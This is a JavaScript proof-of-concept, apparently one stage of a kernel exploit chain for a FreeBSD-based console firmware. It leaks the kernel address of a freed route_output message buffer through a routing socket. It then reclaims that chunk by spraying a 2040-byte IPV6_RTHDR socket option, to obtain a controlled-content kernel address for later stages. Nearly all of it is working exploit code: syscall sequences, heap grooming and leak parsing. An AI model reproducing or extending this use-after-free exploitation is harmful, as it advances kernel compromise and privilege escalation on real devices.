// LINCHPIN weaponization test: leak -> reclaim. route_output frees the +0x88 message-copy chunk
// (free @14.22 0x80d0a3dc, M_RTABLE) before returning, so *(author+0x88) is a freed 2048-zone VA
// (msglen 0x508 -> round_up 0x800). Reclaim it with a persistent, fully-controlled same-zone holder:
// setsockopt(IPV6_RTHDR, 2040B) -> malloc(2040,M_IP6OPT) -> 2048 zone (console-proven alive on 14.00).
// Test WITHOUT a read primitive, in ONE process: RTM_GET(leak VA1, freed) -> RTHDR spray -> RTM_GET
// (leak VA2). If RTHDR accepted (ret 0) AND VA2 != VA1, the RTHDR took the freed chunk => VA1 now
// holds our RTHDR bytes, LIVE + persistent = the controlled-content kernel VA for F7 / pktopts.
// DMAP_base this boot = 0xffffd89d00000000. Read-only (no kernel writes). Lint: ./lint.sh.

function poc_syscall(id, args = []) { return { rax: id, address: native_context.targets.syscall_wrapper, args: args }; }

const AF_ROUTE = 17, SOCK_RAW = 3, RTM_VERSION = 5, RTM_GET = 4;
const RTA_DST = 0x1, RTA_GENMASK = 0x8, RTA_AUTHOR = 0x40;
const RTM_HDR = 0x98, RTM_SEQ_MAGIC = 0x13371337, MSG_DONTWAIT = 0x80, SO_USELOOPBACK = 0x40;
const SYS_WRITE = 0x4, SYS_RECVFROM = 0x1d, SYS_SETSOCKOPT = 0x69, SYS_SOCKET = 0x61, SYS_NANOSLEEP = 0xf0;
const LVL_IPV6 = 41;        // IPPROTO_IPV6
const OPT_RTHDR = 51;       // IPV6_RTHDR
const RTH_LEN = 2040;       // -> malloc(2040) -> 2048 zone
const DMAP_BASE = 0xffffd89d00000000n;
// SOL_SOCKET (0xffff), AF_INET6, SOCK_DGRAM, AF_INET are core.js globals.

let st = null;

function build_rtm(msg) {
  const dst_off = RTM_HDR, genmask_off = dst_off + 0x10, author_off = genmask_off + 0x100;
  const trailing = 0x260;
  const msglen = author_off + 0x100 + trailing; // 0x508 -> round_up 0x800 (2048 zone)
  for (let i = 0; i < msglen; i += 8) write64(msg + i, 0n);
  write16(msg + 0x00, msglen);
  write8(msg + 0x02, RTM_VERSION); write8(msg + 0x03, RTM_GET);
  write32(msg + 0x0c, RTA_DST | RTA_GENMASK | RTA_AUTHOR);
  write32(msg + 0x14, RTM_SEQ_MAGIC);
  write8(msg + dst_off + 0x00, 0x10); write8(msg + dst_off + 0x01, AF_INET);
  write32(msg + dst_off + 0x04, 0x0100007f);
  write8(msg + genmask_off + 0x00, 0xff);
  write8(msg + author_off + 0x00, 0xff); write8(msg + author_off + 0x01, AF_INET6);
  return msglen;
}

function poc_run() {
  const backing = native_context.stage.backing;

  const msg = malloc(0x600);
  const msglen = build_rtm(msg);

  // Type-0 routing header, 2040B: nxt,len=254,type=0,segleft=127,resv, then 127*16B controlled.
  const rth = malloc(RTH_LEN);
  for (let i = 0; i < RTH_LEN; i += 8) write64(rth + i, 0xa5a5a5a5a5a5a5a5n);
  write8(rth + 0, 0);        // ip6r_nxt
  write8(rth + 1, 0xfe);     // ip6r_len = 254 (8-octet units after first 8) -> (254+1)*8 = 2040
  write8(rth + 2, 0);        // ip6r_type = 0
  write8(rth + 3, 0x7f);     // ip6r_segleft = 127 = len/2 (ip6_setpktopt requires this)
  write32(rth + 4, 0);       // reserved

  const reply1 = malloc(0x1000), reply2 = malloc(0x1000);
  const one = malloc(4); write32(one, 1);
  const ts = malloc(0x10); write64(ts + 0, 0n); write64(ts + 8, 10000000n);

  st = { backing, r1_off: reply1 - backing, r2_off: reply2 - backing, cap: 0x1000, msglen };

  const rsock = poc_syscall(SYS_SOCKET, [AF_ROUTE, SOCK_RAW, 0]);
  const ropt = poc_syscall(SYS_SETSOCKOPT, [0, SOL_SOCKET, SO_USELOOPBACK, one, 4]);
  const w1 = poc_syscall(SYS_WRITE, [0, msg, msglen]);
  const nap1 = poc_syscall(SYS_NANOSLEEP, [ts, 0]);
  const rd1 = poc_syscall(SYS_RECVFROM, [0, reply1, st.cap, MSG_DONTWAIT, 0, 0]);
  const isock = poc_syscall(SYS_SOCKET, [AF_INET6, SOCK_DGRAM, 0]);
  const rthc = poc_syscall(SYS_SETSOCKOPT, [0, LVL_IPV6, OPT_RTHDR, rth, RTH_LEN]);
  const w2 = poc_syscall(SYS_WRITE, [0, msg, msglen]);
  const nap2 = poc_syscall(SYS_NANOSLEEP, [ts, 0]);
  const rd2 = poc_syscall(SYS_RECVFROM, [0, reply2, st.cap, MSG_DONTWAIT, 0, 0]);

  rsock.forward = [{ to: ropt, arg: 0 }, { to: w1, arg: 0 }, { to: rd1, arg: 0 }, { to: w2, arg: 0 }, { to: rd2, arg: 0 }];
  isock.forward = [{ to: rthc, arg: 0 }];

  // slots: 0 getpid,1 rsock,2 ropt,3 w1,4 nap1,5 rd1,6 isock,7 rthc,8 w2,9 nap2,10 rd2
  st.rsock = 1; st.rd1 = 5; st.isock = 6; st.rthc = 7; st.rd2 = 10;
  return [rsock, ropt, w1, nap1, rd1, isock, rthc, w2, nap2, rd2];
}

function res32(i) { return stage_view.getInt32(RESULT_OFF + i * 8, true); }

function parse_rbx(reply_off, got) {
  const len = Math.min(got, st.cap);
  let author = -1;
  for (let i = RTM_HDR; i + 1 < len; i++) {
    if (stage_view.getUint8(reply_off + i) === 0xff && stage_view.getUint8(reply_off + i + 1) === 0x1c) { author = i; break; }
  }
  if (author < 0) return null;
  const rbx = stage_view.getBigUint64(reply_off + author + 0x88, true);
  const size = stage_view.getBigUint64(reply_off + author + 0x90, true);
  return { author, rbx, size };
}

function poc_main() {
  if (!st) { beacon('F12R', 'state missing'); flush_beacons(); return; }
  const rs = res32(st.rsock), is = res32(st.isock), rth = res32(st.rthc);
  const g1 = res32(st.rd1), g2 = res32(st.rd2);
  beacon('F12R', `rsock=${rs} isock=${is} rthdr=${rth} recv1=${g1} recv2=${g2}`);
  flush_beacons();
  if (rth !== 0) { beacon('F12R', `VERDICT RTHDR rejected (ret ${rth}, cerror collapses errno to -1) — likely segleft/len ABI; add errno carrier + adjust. No reclaim tested.`); flush_beacons(); return; }
  if (g1 <= 0 || g2 <= 0) { beacon('F12R', `VERDICT missing reply (recv1=${g1} recv2=${g2}); retry.`); flush_beacons(); return; }

  const a = parse_rbx(st.r1_off, g1), b = parse_rbx(st.r2_off, g2);
  if (!a || !b) { beacon('F12R', 'AUTHOR not found in one reply'); flush_beacons(); return; }
  const dmap = (V) => V >= 0xffff800000000000n && V < 0xffffffff00000000n;
  beacon('F12R', `VA1=0x${a.rbx.toString(16)} size1=0x${a.size.toString(16)} phys1=0x${(a.rbx - DMAP_BASE).toString(16)}`);
  beacon('F12R', `VA2=0x${b.rbx.toString(16)} size2=0x${b.size.toString(16)} phys2=0x${(b.rbx - DMAP_BASE).toString(16)}`);
  flush_beacons();

  let v;
  if (!dmap(a.rbx) || !dmap(b.rbx)) v = `one VA not DMAP (VA1 dmap=${dmap(a.rbx)} VA2 dmap=${dmap(b.rbx)}) — parse/offset issue.`;
  else if (a.rbx !== b.rbx) v = `RECLAIM LIKELY: VA2 != VA1 with RTHDR accepted => the IPV6_RTHDR 2040B alloc took the freed 2048-zone chunk at VA1=0x${a.rbx.toString(16)}. That VA now holds our RTHDR bytes (0xa5.. + header), LIVE + persistent. CONTROLLED-CONTENT KERNEL VA ACHIEVED. Next: read-back via pktopts to confirm 0xa5 marker, then aim F7 / forge pktopts opt+0x70 here.`;
  else v = `VA2 == VA1 (0x${a.rbx.toString(16)}): RTHDR did NOT take the freed chunk (landed elsewhere or 2048 freelist not LIFO as assumed). Reclaim needs grooming: pre-exhaust the 2048 freelist, or interleave the RTHDR right after the free. Adjust ordering/spray count.`;
  beacon('F12R', `VERDICT ${v}`);
  flush_beacons();
}
